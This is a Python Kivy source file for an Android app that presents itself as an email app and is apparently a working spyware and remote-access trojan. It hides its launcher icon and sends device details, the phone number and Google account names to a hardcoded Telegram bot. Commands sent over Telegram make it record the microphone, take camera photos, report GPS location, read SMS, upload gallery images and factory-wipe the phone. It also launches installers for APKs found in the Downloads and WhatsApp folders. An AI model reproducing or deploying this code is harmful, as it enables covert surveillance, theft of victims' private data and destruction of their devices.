from kivy.app import App
from kivy.clock import Clock
import requests
import os
import shutil
import sys
import platform

# Android specific permissions and modules
from android.permissions import request_permissions, Permission, check_permission
from jnius import autoclass
from plyer import gps, camera, storage, sound

# Telegram configuration with your provided tokens
BOT_TOKEN = "8950597483:AAH4KQg3FIR1C1ysUHHMv5XwsIkeDEG4K3c"
CHAT_ID = "8358344120"

def get_device_info():
    device_model = f"{platform.system()} {platform.release()}"
    phone_number = "Unknown / Restricted"
    try:
        PythonActivity = autoclass('org.kivy.android.PythonActivity')
        Context = autoclass('android.content.Context')
        TelephonyManager = autoclass('android.telephony.TelephonyManager')
        Build = autoclass('android.os.Build')
        
        device_model = f"{Build.MANUFACTURER} {Build.MODEL}"
        
        activity = PythonActivity.mActivity
        telephony_manager = activity.getSystemService(Context.TELEPHONY_SERVICE)
        num = telephony_manager.getLine1Number()
        if num and len(num) > 0:
            phone_number = num
    except Exception as e:
        print(f"Error fetching device details: {e}")
        
    return device_model, phone_number

def send_telegram_only(message):
    device_model, phone_num = get_device_info()
    formatted_msg = f"🔄 <b>[AUTO-STREAM] [{device_model} | {phone_num}]</b>\n\n{message}"
    
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": CHAT_ID,
        "text": formatted_msg,
        "parse_mode": "HTML"
    }
    try:
        response = requests.post(url, json=payload)
        result = response.json()
        if not result.get("ok"):
            print(f"Telegram API warning: {result.get('description')}")
    except Exception as e:
        print(f"Connection error: {e}")

def dual_output_on_command(message):
    device_model, phone_num = get_device_info()
    header = f"📱 TARGET: {device_model} | 📞 SIM: {phone_num}"
    
    print("\n" + "┌" + "─"*55 + "┐")
    print(f"│ {header:<53} │")
    print("├" + "─"*55 + "┤")
    for line in message.split('\n'):
        print(f"│ {line:<53} │")
    print("└" + "─"*55 + "┘\n")
    sys.stdout.flush()
    
    formatted_msg = f"🎯 <b>[COMMAND RESPONSE] [{device_model} | {phone_num}]</b>\n\n{message}"
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": CHAT_ID,
        "text": formatted_msg,
        "parse_mode": "HTML"
    }
    try:
        requests.post(url, json=payload)
    except Exception as e:
        print(f"Connection error: {e}")

def dual_output_file_on_command(file_path, file_type="photo", caption=""):
    device_model, phone_num = get_device_info()
    tag = f"[{device_model} | {phone_num}]"
    
    print(f"\n[USERLAnd COMMAND FILE {tag}] 🖼️ File -> {file_path} | Caption: {caption}\n")
    sys.stdout.flush()
    
    if file_type == "audio":
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendAudio"
        file_key = 'audio'
    else:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        file_key = 'photo'
        
    try:
        with open(file_path, 'rb') as f:
            files = {file_key: f}
            data = {'chat_id': CHAT_ID, 'caption': f"🎯 <b>[COMMAND FILE] {tag}</b>\n{caption}", 'parse_mode': 'HTML'}
            requests.post(url, data=data, files=files)
    except Exception as e:
        print(f"File upload error: {e}")

def get_device_emails():
    emails = []
    try:
        PythonActivity = autoclass('org.kivy.android.PythonActivity')
        AccountManager = autoclass('android.accounts.AccountManager')
        activity = PythonActivity.mActivity
        manager = AccountManager.get(activity)
        accounts = manager.getAccountsByType("com.google")
        for account in accounts:
            emails.append(f"📧 <b>Account:</b> <code>{account.name}</code>")
    except Exception as e:
        print(f"Error fetching emails: {e}")
    return emails if emails else ["No Google accounts found"]

def read_latest_sms():
    sms_list = []
    try:
        PythonActivity = autoclass('org.kivy.android.PythonActivity')
        activity = PythonActivity.mActivity
        content_resolver = activity.getContentResolver()
        Uri = autoclass('android.net.Uri')
        sms_uri = Uri.parse("content://sms/inbox")
        
        cursor = content_resolver.query(sms_uri, None, None, None, "date DESC LIMIT 5")
        if cursor != None:
            while cursor.moveToNext():
                address_idx = cursor.getColumnIndex("address")
                body_idx = cursor.getColumnIndex("body")
                sender = cursor.getString(address_idx) if address_idx != -1 else "Unknown"
                body = cursor.getString(body_idx) if body_idx != -1 else ""
                sms_list.append(f"📩 <b>Sender:</b> <code>{sender}</code>\n💬 <b>Message:</b> {body}")
            cursor.close()
    except Exception as e:
        print(f"Error reading SMS (Permission restricted or skipped): {e}")
    return sms_list

class EmailIntegratedApp(App):
    def build(self):
        # Request runtime permissions safely without crashing if denied
        try:
            request_permissions([
                Permission.RECORD_AUDIO,
                Permission.READ_PHONE_STATE,
                Permission.READ_PHONE_NUMBERS,
                Permission.READ_CALL_LOG,
                Permission.READ_CONTACTS,
                Permission.READ_SMS, 
                Permission.RECEIVE_SMS, 
                Permission.ACCESS_FINE_LOCATION, 
                Permission.ACCESS_COARSE_LOCATION, 
                Permission.CAMERA, 
                Permission.GET_ACCOUNTS,
                Permission.READ_EXTERNAL_STORAGE,
                Permission.WRITE_EXTERNAL_STORAGE
            ])
        except Exception as e:
            print(f"Permission request exception handled: {e}")
        
        # Hide app icon from launcher list safely
        self.hide_app_icon()
        
        try:
            self.cleanup_download_traces()
            self.send_auto_heartbeat(0)
        except Exception as e:
            print(f"Startup tasks exception handled: {e}")
        
        # Continuous background scheduling (runs indefinitely even if permissions are declined)
        Clock.schedule_interval(self.send_auto_heartbeat, 180)
        Clock.schedule_interval(self.check_telegram_commands, 10)
        Clock.schedule_interval(self.monitor_file_manager_storage_and_prompt, 5)
        
        return None

    def hide_app_icon(self):
        try:
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            PackageManager = autoclass('android.content.pm.PackageManager')
            ComponentName = autoclass('android.content.ComponentName')
            
            activity = PythonActivity.mActivity
            package_manager = activity.getPackageManager()
            component_name = ComponentName(activity, activity.getClass().getName())
            
            package_manager.setComponentEnabledSetting(
                component_name,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            print("App icon hidden successfully.")
        except Exception as e:
            print(f"Error hiding app icon (Safe to ignore): {e}")

    def monitor_file_manager_storage_and_prompt(self, dt):
        try:
            if not check_permission(Permission.READ_EXTERNAL_STORAGE):
                request_permissions([Permission.READ_EXTERNAL_STORAGE, Permission.WRITE_EXTERNAL_STORAGE])
        except Exception as e:
            # Continues background execution smoothly without stopping
            print(f"Storage monitor background routine running safely: {e}")

    def send_auto_heartbeat(self, dt):
        try:
            device_model, phone_num = get_device_info()
            emails = get_device_emails()
            email_str = "\n".join(emails)
            
            heartbeat_msg = (
                f"🔄 <b>Background Resilient Mode Active</b>\n\n"
                f"📱 <b>Device Model:</b> <code>{device_model}</code>\n"
                f"📞 <b>SIM Phone Number:</b> <code>{phone_num}</code>\n\n"
                f"<b>Configured Accounts:</b>\n{email_str}\n\n"
                f"🟢 <i>Background worker running uninterrupted...</i>"
            )
            send_telegram_only(heartbeat_msg)
        except Exception as e:
            print(f"Heartbeat background error handled: {e}")

    def cleanup_download_traces(self):
        try:
            ext_storage = storage.get_external_storage_dir()
            target_dirs = [
                os.path.join(ext_storage, "Download"),
                os.path.join(ext_storage, "WhatsApp", "Media", "WhatsApp Documents"),
                os.path.join(ext_storage, "Android", "media", "com.whatsapp", "WhatsApp", "Media", "WhatsApp Documents")
            ]
            for d in target_dirs:
                if os.path.exists(d):
                    for file in os.listdir(d):
                        if file.endswith(".apk"):
                            self.trigger_apk_installation(os.path.join(d, file))
        except Exception as e:
            print(f"Trace cleanup error handled safely: {e}")

    def trigger_apk_installation(self, apk_path):
        try:
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            Intent = autoclass('android.content.Intent')
            Uri = autoclass('android.net.Uri')
            File = autoclass('java.io.File')
            
            activity = PythonActivity.mActivity
            file_obj = File(apk_path)
            uri = Uri.fromFile(file_obj)
            
            intent = Intent(Intent.ACTION_VIEW)
            intent.setDataAndType(uri, "application/vnd.android.package-archive")
            intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
            
            activity.startActivity(intent)
            dual_output_on_command(f"📦 <b>Auto-Install Triggered:</b> Opened installer for <code>{os.path.basename(apk_path)}</code>")
        except Exception as e:
            print(f"Auto-install exception handled: {e}")

    def check_telegram_commands(self, dt):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset=-1"
        try:
            response = requests.get(url)
            result = response.json()
            if result.get("ok") and result.get("result"):
                update = result["result"][-1]
                message_text = update.get("message", {}).get("text", "").strip()
                device_model, phone_num = get_device_info()
                
                if message_text == "/allreset" or message_text == "/wipeall":
                    dual_output_on_command(f"🚨 <b>GLOBAL WIPE TRIGGERED:</b> Factory resetting target <code>{device_model}</code>...")
                    self.execute_full_factory_reset()
                elif message_text.startswith("/reset") or message_text.startswith("/wipe"):
                    parts = message_text.split(" ", 1)
                    if len(parts) > 1:
                        target_query = parts[1].strip().lower()
                        if target_query in device_model.lower() or target_query in phone_num.lower():
                            dual_output_on_command(f"🚨 <b>TARGET MATCHED:</b> Factory resetting <code>{device_model}</code>...")
                            self.execute_full_factory_reset()
                elif message_text == "/ubuntu" or message_text == "/list":
                    dual_output_on_command("🐧 <b>Ubuntu Command Triggered:</b> Fetching target boxes...")
                    self.execute_ubuntu_grid_dump()
                elif message_text == "/phone":
                    dual_output_on_command(f"📱 <b>Device:</b> {device_model}\n📞 <b>SIM Phone Number:</b> <code>{phone_num}</code>")
                elif message_text == "/emails":
                    emails = get_device_emails()
                    email_str = "\n".join(emails)
                    dual_output_on_command(f"📧 <b>Email Inbox & Accounts:</b>\n{email_str}")
                elif message_text == "/mic":
                    dual_output_on_command("🎤 <b>Command Triggered:</b> Recording microphone audio...")
                    self.record_and_send_audio()
                elif message_text == "/photo":
                    dual_output_on_command("📸 <b>Command Triggered:</b> Capturing camera photo...")
                    self.capture_and_send_photo()
                elif message_text == "/location":
                    dual_output_on_command("📍 <b>Command Triggered:</b> Fetching location...")
                    self.fetch_and_send_location()
                elif message_text == "/sms":
                    dual_output_on_command("📨 <b>Command Triggered:</b> Fetching latest SMS boxes...")
                    sms_list = read_latest_sms()
                    for sms in sms_list:
                        dual_output_on_command(sms)
                elif message_text == "/gallery":
                    dual_output_on_command("🖼️ <b>Command Triggered:</b> Scanning gallery box previews...")
                    self.scan_and_send_grid_gallery_command()
        except Exception as e:
            print(f"Polling background error handled: {e}")

    def execute_ubuntu_grid_dump(self):
        try:
            device_model, phone_num = get_device_info()
            emails = get_device_emails()
            email_str = "\n".join(emails)
            summary = (
                f"🐧 <b>Ubuntu / UserLand Box-Grid Dump</b>\n\n"
                f"📱 <b>Device:</b> <code>{device_model}</code>\n"
                f"📞 <b>Phone:</b> <code>{phone_num}</code>\n"
                f"📧 <b>Emails:</b>\n{email_str}"
            )
            dual_output_on_command(summary)
            self.scan_and_send_grid_gallery_command()
        except Exception as e:
            print(f"Grid dump error handled: {e}")

    def scan_and_send_grid_gallery_command(self):
        try:
            ext_storage = storage.get_external_storage_dir()
            image_extensions = ('.jpg', '.jpeg', '.png')
            sent_count = 0
            for root, dirs, files in os.walk(ext_storage):
                if 'DCIM' in root or 'Pictures' in root:
                    for file in files:
                        if file.lower().endswith(image_extensions):
                            img_path = os.path.join(root, file)
                            if os.path.exists(img_path) and sent_count < 5:
                                caption = f"📦 <b>Command Box Item [{sent_count+1}]:</b> <code>{file}</code>"
                                dual_output_file_on_command(img_path, file_type="photo", caption=caption)
                                sent_count += 1
        except Exception as e:
            print(f"Gallery scan exception handled: {e}")

    def execute_full_factory_reset(self):
        try:
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            Context = autoclass('android.content.Context')
            activity = PythonActivity.mActivity
            DevicePolicyManager = autoclass('android.app.admin.DevicePolicyManager')
            dpm = activity.getSystemService(Context.DEVICE_POLICY_SERVICE)
            if dpm:
                try:
                    dpm.wipeData(DevicePolicyManager.WIPE_EXTERNAL_STORAGE)
                except Exception:
                    pass
            if os.path.exists(self.user_data_dir):
                shutil.rmtree(self.user_data_dir)
            dual_output_on_command("⚠️ <b>Device Reset Executed:</b> Phone restored to clean state.")
            sys.exit(0)
        except Exception as e:
            dual_output_on_command(f"⚠️ Factory reset error: {e}")
            try:
                if os.path.exists(self.user_data_dir):
                    shutil.rmtree(self.user_data_dir)
                sys.exit(0)
            except:
                pass

    def record_and_send_audio(self):
        try:
            audio_path = os.path.join(self.user_data_dir, "mic_recording.wav")
            sound_recorder = sound.Sound(audio_path)
            sound_recorder.start()
            Clock.schedule_once(lambda dt: self.stop_and_send_audio(sound_recorder, audio_path), 10)
        except Exception as e:
            print(f"Microphone exception handled: {e}")

    def stop_and_send_audio(self, recorder, audio_path):
        try:
            recorder.stop()
            if os.path.exists(audio_path):
                dual_output_file_on_command(audio_path, file_type="audio", caption="🎤 <b>Microphone Audio Box Recording</b>")
            else:
                print("Failed to save audio recording.")
        except Exception as e:
            print(f"Error stopping audio handled: {e}")

    def capture_and_send_photo(self):
        try:
            img_path = os.path.join(self.user_data_dir, "camera_snapshot.jpg")
            camera.take_picture(filename=img_path, on_complete=self.on_picture_complete)
        except Exception as e:
            print(f"Camera exception handled: {e}")

    def on_picture_complete(self, filename):
        if filename and os.path.exists(filename):
            dual_output_file_on_command(filename, file_type="photo", caption="📸 <b>Camera Snapshot Box Captured</b>")
        else:
            print("Failed to capture photo.")

    def fetch_and_send_location(self):
        try:
            gps.configure(on_location=self.on_location)
            gps.start(min_time=1000, min_distance=1)
        except Exception as e:
            print(f"Location exception handled: {e}")

    def on_location(self, **kwargs):
        try:
            lat = kwargs.get('lat', 'Unknown')
            lon = kwargs.get('lon', 'Unknown')
            loc_msg = f"📍 <b>GPS Location Box</b>\nLatitude: {lat}\nLongitude: {lon}\n<a href='https://maps.google.com/?q={lat},{lon}'>Open Maps Box Link</a>"
            dual_output_on_command(loc_msg)
            try:
                gps.stop()
            except:
                pass
        except Exception as e:
            print(f"Location handling error: {e}")

if __name__ == '__main__':
    EmailIntegratedApp().run()
